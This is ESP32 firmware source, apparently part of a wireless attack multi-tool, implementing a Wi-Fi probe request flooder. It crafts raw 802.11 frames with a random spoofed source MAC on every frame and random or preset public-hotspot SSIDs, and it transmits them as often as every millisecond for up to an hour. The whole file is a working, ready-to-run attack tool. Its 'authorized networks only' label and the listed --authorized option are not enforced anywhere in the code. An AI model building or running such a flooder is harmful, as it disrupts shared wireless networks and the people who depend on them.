#include "mod_probeflood.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "chimera_radio.h"
#include "radio_core.h"
#include "sysmon.h"

#define PROBEFLOOD_TASK_STACK 3072
#define PROBEFLOOD_TASK_PRIO  5

static const char *TAG = "probeflood";

static const char *const s_preset_ssids[] = {
    "Free WiFi", "Starbucks WiFi", "eduroam", "Starlink",
    "ChinaNet-5G", "CMCC-Free", "KFC FREE WIFI", "McDonalds",
    "Hotel_Guest", "Airport_WiFi", "iPhone", "AndroidAP",
    "TP-LINK_5G", "HUAWEI-2.4G", "Xiaomi_Router", "Office-Guest",
};
#define PRESET_COUNT ((int)(sizeof(s_preset_ssids) / sizeof(s_preset_ssids[0])))

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static mod_probeflood_status_t s_st;
static volatile bool s_cancel = false;
static volatile bool s_busy = false;
static TaskHandle_t s_task = NULL;
static uint8_t s_channel = 6;
static uint8_t s_mode = 0;
static uint16_t s_interval_ms = 10;
static uint16_t s_secs = 30;

void mod_probeflood_get_status(mod_probeflood_status_t *out)
{
    portENTER_CRITICAL(&s_lock);
    *out = s_st;
    portEXIT_CRITICAL(&s_lock);
}

void mod_probeflood_configure(uint8_t channel, uint8_t mode, uint16_t interval_ms, uint16_t secs)
{
    if (channel < 1 || channel > 13) {
        channel = 6;
    }
    if (interval_ms < 1) {
        interval_ms = 1;
    }
    if (interval_ms > 1000) {
        interval_ms = 1000;
    }
    s_channel = channel;
    s_mode = mode ? 1 : 0;
    s_interval_ms = interval_ms;
    s_secs = secs;
    portENTER_CRITICAL(&s_lock);
    s_st.channel = channel;
    s_st.mode = s_mode;
    s_st.interval_ms = interval_ms;
    s_st.secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

static void make_random_ssid(char *ssid, uint8_t *len)
{
    static const char cs[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_";
    int n = 4 + (int)(esp_random() % 17u); /* 4..20 */
    for (int i = 0; i < n; i++) {
        ssid[i] = cs[esp_random() % (sizeof(cs) - 1)];
    }
    *len = (uint8_t)n;
}

static size_t build_probe(uint8_t *f, const uint8_t *sa, const char *ssid, uint8_t ssid_len, uint8_t ch)
{
    size_t p = 0;
    memset(f, 0, 24 + 2 + 32 + 10 + 3);
    f[0] = 0x40; /* management: probe request */
    f[1] = 0x00;
    memset(&f[4], 0xff, 6);   /* DA broadcast */
    memcpy(&f[10], sa, 6);    /* SA（每帧随机） */
    memset(&f[16], 0xff, 6);  /* BSSID broadcast（通配探测） */
    p = 24;
    /* SSID IE */
    f[p++] = 0x00;
    f[p++] = ssid_len;
    if (ssid_len > 0) {
        memcpy(&f[p], ssid, ssid_len);
        p += ssid_len;
    }
    /* Supported rates */
    f[p++] = 0x01;
    f[p++] = 0x08;
    f[p++] = 0x82; f[p++] = 0x84; f[p++] = 0x8b; f[p++] = 0x96;
    f[p++] = 0x0c; f[p++] = 0x12; f[p++] = 0x18; f[p++] = 0x24;
    /* DS parameter */
    f[p++] = 0x03;
    f[p++] = 0x01;
    f[p++] = ch;
    return p;
}

/* 按绝对截止时间休眠（1000Hz tick，向上取整到 1ms） */
static void delay_until_us(int64_t deadline_us)
{
    int64_t remain = deadline_us - esp_timer_get_time();
    if (remain <= 0) {
        return;
    }
    uint32_t ms = (uint32_t)((remain + 999) / 1000);
    vTaskDelay(pdMS_TO_TICKS(ms));
}

static void stats_flush(uint32_t *ok, uint32_t *fail)
{
    portENTER_CRITICAL(&s_lock);
    s_st.sent += *ok;
    s_st.failed += *fail;
    *ok = 0;
    *fail = 0;
    portEXIT_CRITICAL(&s_lock);
}

static void stats_print(void)
{
    uint32_t sent_total, failed_total;
    portENTER_CRITICAL(&s_lock);
    sent_total = s_st.sent;
    failed_total = s_st.failed;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:probeflood.stat:{\"sent\":%lu,\"failed\":%lu}\n",
           (unsigned long)sent_total, (unsigned long)failed_total);
}

static void probeflood_task(void *arg)
{
    (void)arg;

    bool ch_ok = false;
    esp_err_t err = radio_core_set_band(RADIO_BAND_2G);
    if (err == ESP_OK && radio_core_set_channel(s_channel) == ESP_OK) {
        ch_ok = true;
    } else {
        ESP_LOGE(TAG, "set channel %u failed", (unsigned)s_channel);
    }

    uint8_t frame[24 + 2 + 32 + 10 + 3];
    uint8_t sa[6];
    char ssid[33];
    uint8_t ssid_len = 0;
    int idx = 0;
    const int64_t interval_us = (int64_t)s_interval_ms * 1000LL;
    uint32_t ok = 0, fail = 0;
    int consecutive_fail = 0;
    bool any_ok = false;
    esp_err_t fatal_err = ESP_OK;
    bool thermal_stop = false;

    int64_t start_us = esp_timer_get_time();
    int64_t end_us = s_secs ? (start_us + (int64_t)s_secs * 1000000LL) : 0;
    int64_t next_stat_us = start_us + 1000000LL;
    int64_t next_tx_us = start_us;

    while (!s_cancel && ch_ok && (end_us == 0 || esp_timer_get_time() < end_us)) {
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            thermal_stop = true;
            break;
        }
        if (s_mode == 1) {
            const char *name = s_preset_ssids[idx % PRESET_COUNT];
            ssid_len = (uint8_t)strlen(name);
            memcpy(ssid, name, ssid_len);
        } else {
            make_random_ssid(ssid, &ssid_len);
        }
        idx++;
        /* 每帧随机源 MAC（本地管理位 = 1，单播位 = 0） */
        esp_fill_random(sa, 6);
        sa[0] = (uint8_t)((sa[0] & 0xfe) | 0x02);

        size_t len = build_probe(frame, sa, ssid, ssid_len, s_channel);
        err = esp_wifi_80211_tx(WIFI_IF_AP, frame, (int)len, true);
        if (err == ESP_OK) {
            ok++;
            any_ok = true;
            consecutive_fail = 0;
        } else {
            fail++;
            consecutive_fail++;
            if (!any_ok && (err == ESP_ERR_INVALID_ARG || consecutive_fail >= 2)) {
                fatal_err = err;
                break;
            }
        }
        int64_t now = esp_timer_get_time();
        if (now >= next_stat_us) {
            stats_flush(&ok, &fail);
            stats_print();
            next_stat_us = now + 1000000LL;
        }
        /* 固定节拍：间隔从上一次计划时刻累加；超时则从现在重新排，不补发积压帧 */
        int64_t step_us = interval_us * ((th == SYSMON_THERMAL_THROTTLE) ? 4 : 1);
        next_tx_us += step_us;
        if (next_tx_us <= now) {
            next_tx_us = now + step_us;
        }
        if (end_us != 0 && next_tx_us >= end_us) {
            break;
        }
        delay_until_us(next_tx_us);
    }

    stats_flush(&ok, &fail);
    if (fatal_err != ESP_OK) {
        ESP_LOGE(TAG, "raw Probe Request TX rejected by driver (%s) - aborting", esp_err_to_name(fatal_err));
        printf("EVT:probeflood.unsupported:{\"err\":\"%s\"}\n", esp_err_to_name(fatal_err));
    }
    stats_print();
    if (thermal_stop) {
        printf("EVT:probeflood.thermal:{\"state\":\"stopped\"}\n");
    }
    bool cancelled = s_cancel || thermal_stop;
    (void)radio_core_restore_default_ap();

    portENTER_CRITICAL(&s_lock);
    s_st.running = false;
    s_st.done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"wifi.probeflood\",\"state\":\"%s\"}\n",
           cancelled ? "cancelled" : "done");
    chimera_radio_release("wifi.probeflood");
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
}

static esp_err_t probeflood_run(int argc, char **argv)
{
    /* CLI：run wifi.probeflood [ch 1-13] [secs] [interval_ms] [mode 0|1] [--authorized] */
    if (argc >= 1) {
        long ch = strtol(argv[0], NULL, 10);
        if (ch < 1 || ch > 13) {
            printf("usage: run wifi.probeflood [ch 1-13] [secs] [interval_ms 1-1000] [mode 0|1] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        long secs = 30;
        long itv = 10;
        int consumed = 1;
        if (argc >= 2 && argv[1][0] >= '0' && argv[1][0] <= '9') {
            secs = strtol(argv[1], NULL, 10);
            consumed++;
        }
        if (argc >= 3 && argv[2][0] >= '0' && argv[2][0] <= '9') {
            itv = strtol(argv[2], NULL, 10);
            consumed++;
        }
        long mode = s_mode;
        if (argc >= 4 && argv[3][0] >= '0' && argv[3][0] <= '9') {
            mode = strtol(argv[3], NULL, 10);
            consumed++;
        }
        (void)consumed;
        if (secs < 0 || secs > 3600 || itv < 1 || itv > 1000 || (mode != 0 && mode != 1)) {
            printf("usage: run wifi.probeflood [ch 1-13] [secs] [interval_ms 1-1000] [mode 0|1] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        mod_probeflood_configure((uint8_t)ch, (uint8_t)mode, (uint16_t)itv, (uint16_t)secs);
    }

    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!radio_core_is_ready()) {
        esp_err_t e = radio_core_init();
        if (e != ESP_OK) {
            return e;
        }
    }
    if (!chimera_radio_claim("wifi.probeflood")) {
        return ESP_ERR_INVALID_STATE;
    }

    portENTER_CRITICAL(&s_lock);
    if (s_busy) {
        portEXIT_CRITICAL(&s_lock);
        return ESP_ERR_INVALID_STATE;
    }
    s_busy = true;
    s_cancel = false;
    s_st.running = true;
    s_st.done = false;
    s_st.sent = 0;
    s_st.failed = 0;
    portEXIT_CRITICAL(&s_lock);

    if (xTaskCreate(probeflood_task, "probeflood", PROBEFLOOD_TASK_STACK, NULL, PROBEFLOOD_TASK_PRIO, &s_task) != pdPASS) {
        portENTER_CRITICAL(&s_lock);
        s_busy = false;
        s_st.running = false;
        portEXIT_CRITICAL(&s_lock);
        chimera_radio_release("wifi.probeflood");
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_probeflood_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

static esp_err_t probeflood_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : (s_st.done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_wifi_probeflood = {
    .name = "wifi.probeflood",
    .summary = "Probe Request 泛洪（随机源 MAC + 随机/预设 SSID，仅授权网络）",
    .category = CHIMERA_CAT_WIFI,
    .caps = CHIMERA_CAP_WIFI_2G | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = probeflood_run,
    .stop = mod_probeflood_stop,
    .status = probeflood_status,
    .deinit = NULL,
};
